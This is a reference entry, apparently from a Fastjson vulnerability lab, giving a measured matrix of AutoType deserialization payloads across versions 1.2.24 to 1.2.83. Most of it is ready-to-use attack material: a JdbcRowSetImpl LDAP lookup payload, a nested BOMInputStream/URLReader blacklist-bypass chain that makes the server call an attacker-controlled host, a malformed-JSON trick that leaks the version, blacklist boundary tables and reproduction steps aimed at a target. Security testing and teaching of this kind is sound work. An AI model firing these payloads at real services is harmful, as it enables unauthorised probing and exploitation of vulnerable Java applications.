---
id: dnslog-version-matrix
title: DNSLog Probing Payload Version Matrix (Measured)
category: FastJSON Version Detection
navLabel: DNSLog Version Matrix
navOrder: 4
learnOrder: 5
difficulty: Intermediate
affected: all
scenario: dnslog-version-matrix
businessEndpoint: /api/parse
businessField: prefs
summary: "DNSLog probing payloads change with the Fastjson version. The AutoType blacklist tightens release by release: URL, InetAddress, and JdbcRowSetImpl are blocked from 1.2.47, InetAddress is also blocked from 1.2.68, and at 1.2.83 the entire commons-io family is blocked. Choose the gadget by version. Includes the measured matrix and a local listener verification method."
source: v2
versions: all
---

# DNSLog Probing Payload Version Matrix (Measured)

## Key findings first

**It changes, and it changes a lot.** The same DNSLog payload produces results ranging from "callback triggered" to "blocked by the blacklist" across versions, because Fastjson's AutoType blacklist tightens with each release:

| Version | Key change | DNSLog probing availability |
|---|---|---|
| 1.2.24 | AutoType fully enabled by default, no blacklist | Almost any gadget works |
| 1.2.47 | Blacklist introduced; `java.net.URL`, `InetAddress`, `JdbcRowSetImpl`, and all commons-io classes are blocked | Blacklist bypass required (`BOMInputStream` chain) |
| 1.2.68 | Blacklist expanded; `java.net.InetAddress` is also blocked | Same as above |
| 1.2.80 | Expanded further; `java.io.FileOutputStream` is blocked | Same as above |
| 1.2.83 | The entire commons-io family is blocked | **No** usable DNS chain in pure parsing |

## 1. Measured matrix: payload × version

Test conditions: JDK8, commons-io 2.6, mysql 5.1.47, `/api/parse` (`autoTypeEnabled=true`).
Criterion: `DNS-TRIGGERED` = the local HTTP listener receives a real request, or the exception message contains the probe hostname.

| payload | 1.2.24 | 1.2.47 | 1.2.68 | 1.2.80 | 1.2.83 |
|---|---|---|---|---|---|
| `java.net.URL` (standalone) | PARSED ⚠️ | BLOCK | BLOCK | BLOCK | BLOCK |
| `java.net.InetAddress` | OTHER | OTHER | BLOCK | BLOCK | BLOCK |
| `com.sun.rowset.JdbcRowSetImpl` (LDAP) | **DNS ✅** | BLOCK | BLOCK | BLOCK | BLOCK |
| `jdk.nashorn.api.scripting.URLReader` | NO-CTOR | BLOCK | BLOCK | BLOCK | BLOCK |
| **`BOMInputStream` + `URLReader`** | NO-CTOR | **DNS ✅** | **DNS ✅** | **DNS ✅** | BLOCK |
| `AutoCloseable` + `URLReader` | NO-CTOR | PARSED | PARSED | PARSED | PARSED |
| `ReaderInputStream` + `URLReader` | PARSED | PARSED | PARSED | PARSED | BLOCK |

> **Key difference 1**: `PARSED` only means the object was constructed successfully; **no network request is made**.
> `java.net.URL` parses successfully on 1.2.24, but `val` goes through string construction and does not call `openConnection()`.
> The constructor/setter must actually read data (`BOMInputStream` constructor reads the stream, `JdbcRowSetImpl.autoCommit` triggers a lookup) for DNS to be triggered.
>
> **Key difference 2**: `BOMInputStream` reports `NO-CTOR` on 1.2.24 (no default constructor, so fastjson cannot instantiate it),
> so 1.2.24 must use `JdbcRowSetImpl`; from 1.2.47 to 1.2.80 it is the opposite — `JdbcRowSetImpl` is blacklisted, while nested `BOMInputStream` works.

## 2. Local listener verification (recommended)

Do not rely only on whether the DNSLog platform "has a record" — delay and caching can cause false judgements. Use a local listener for conclusive evidence:

```python
import http.server, socketserver, threading
hits = []
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(self.path)
        self.send_response(200); self.send_header('Content-Length','2'); self.end_headers()
        self.wfile.write(b'ok')
    def log_message(self, *a): pass
socketserver.TCPServer.allow_reuse_address = True
srv = socketserver.TCPServer(("127.0.0.1", 9911), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()
```

Replace the domain in the payload with `http://127.0.0.1:9911/<version-marker>`, send the request, and check whether that path appears in `hits`.

Measured results (the same payload template for every version, only the path marker changed):

| Version | Listener hit | Path |
|---|---|---|
| 1.2.24 | ❌ | — (`BOMInputStream` has no default constructor) |
| 1.2.47 | ✅ | `/dns-proof-v1247` |
| 1.2.68 | ✅ | `/dns-proof-v1268` |
| 1.2.80 | ✅ | `/dns-proof-v1280` |
| 1.2.83 | ❌ | — (`BOMInputStream` is blacklisted) |

## 3. Selecting a payload by version

### 3.1 1.2.24 (no blacklist)

```
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://YOUR-DNSLOG-DOMAIN/x","autoCommit":true}
```

Measured: a local LDAP listener (port 3917) received a connection.

> **Do not use `java.net.URL`**: under 1.2.24 it returns `parsedType=java.net.URL` but **does not initiate a connection**,
> because `val` goes through string construction and never calls `openConnection()`. The local HTTP listener received no request in testing.

### 3.2 1.2.47 / 1.2.68 / 1.2.80 (blacklist bypass)

`java.net.URL` is blocked; use the commons-io `BOMInputStream` constructor to read the URL:

```json
{
  "x": {
    "@type": "java.lang.AutoCloseable",
    "@type": "org.apache.commons.io.input.BOMInputStream",
    "delegate": {
      "@type": "org.apache.commons.io.input.ReaderInputStream",
      "reader": {
        "@type": "jdk.nashorn.api.scripting.URLReader",
        "url": "http://YOUR-DNSLOG-DOMAIN/"
      },
      "charsetName": "UTF-8",
      "bufferSize": 1024
    },
    "boms": [
      {
        "@type": "org.apache.commons.io.ByteOrderMark",
        "charsetName": "UTF-8",
        "bytes": [70]
      }
    ]
  }
}
```

Measured: all three versions sent requests to local port 9911, with the paths carrying `v1247`/`v1268`/`v1280` markers respectively.

> This is a DNSLog probing payload that works across **1.2.47~1.2.80**.

### 3.3 1.2.83

`BOMInputStream`, `ReaderInputStream`, `TeeInputStream`, and `WriterOutputStream` are all blacklisted. In testing, none of the following payloads triggered DNS:

- `java.net.URL` / `InetAddress` / `Inet4Address`
- `JdbcRowSetImpl` (LDAP)
- `URLReader` (direct / via AutoCloseable / via Throwable)
- `HikariConfig` + `jdbcUrl`
- `JndiObjectFactoryBean`
- `BasicDataSource`
- All commons-io classes

**Under pure parsing, 1.2.83 has no usable DNSLog trigger chain.** For this version, switch to the "exception echo" method (see the next section).

## 4. A more reliable alternative: exception-based version probing (all versions)

Without relying on DNS, use malformed JSON to make fastjson leak its own version number in an exception message:

```
{"@type":"java.lang.AutoCloseable"
```

(the final `}` is deliberately missing)

Measured exception messages from `/api/parse` for each version:

| Version | Version number leaked in the exception |
|---|---|
| 1.2.24 | None (syntax error, but no version) |
| 1.2.47 | `1.2.47` |
| 1.2.68 | `1.2.68` |
| 1.2.80 | **`1.2.76`** (upstream constant bug; actually 1.2.80) |
| 1.2.83 | `1.2.83` |

> The `JSON.VERSION` constant in 1.2.80 says `1.2.76`; this is a known upstream fastjson issue.
> When `1.2.76` appears, judge the version as 1.2.80 (1.2.76 was never released separately).

## 5. Measured blacklist boundaries

`{"@type":"<class>"}` probes whether each version allows the class:

| Class | 1.2.24 | 1.2.47 | 1.2.68 | 1.2.80 | 1.2.83 |
|---|---|---|---|---|---|
| `java.net.URL` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `java.net.InetAddress` | OK | OK | BLOCK | BLOCK | BLOCK |
| `java.net.Inet4Address` | OK | OK | OK | OK | OK |
| `com.sun.rowset.JdbcRowSetImpl` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `jdk.nashorn.api.scripting.URLReader` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `org.apache.commons.io.input.BOMInputStream` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `org.apache.commons.io.input.ReaderInputStream` | OK | BLOCK | BLOCK | BLOCK | BLOCK |
| `java.io.FileOutputStream` | OK | NO-CTOR | NO-CTOR | BLOCK | BLOCK |
| `com.zaxxer.hikari.HikariConfig` | OK | OK | BLOCK | BLOCK | BLOCK |
| `org.springframework.jndi.JndiObjectFactoryBean` | OK | BLOCK | BLOCK | BLOCK | BLOCK |

> Note: `BOMInputStream` has been marked BLOCK since 1.2.47, but it **still works when nested inside `AutoCloseable`** —
> the blacklist only blocks the top-level `@type`, not nested fields. This is why section 3.2 works across the three versions.

## 6. Reproduction steps

1. Confirm the target version (prefer the exception echo method in section 4);
2. Take the corresponding payload from section 3 by version;
3. Replace `YOUR-DNSLOG-DOMAIN` with your DNSLog root domain;
4. Start a local listener per section 2 to verify that the chain really triggers, then move to a real DNSLog platform;
5. If no callback occurs, check the blacklist boundary (section 5) to confirm whether the class is allowed in the target version.

## Source

- Test environment: fastjson-range-v2 2.0.16, JDK 1.8.0_191, `/api/parse`
- Version matrix: 1.2.24 / 1.2.47 / 1.2.68 / 1.2.80 / 1.2.83
- Related entries: `detect-dnslog`, `detect-autoCloseable`
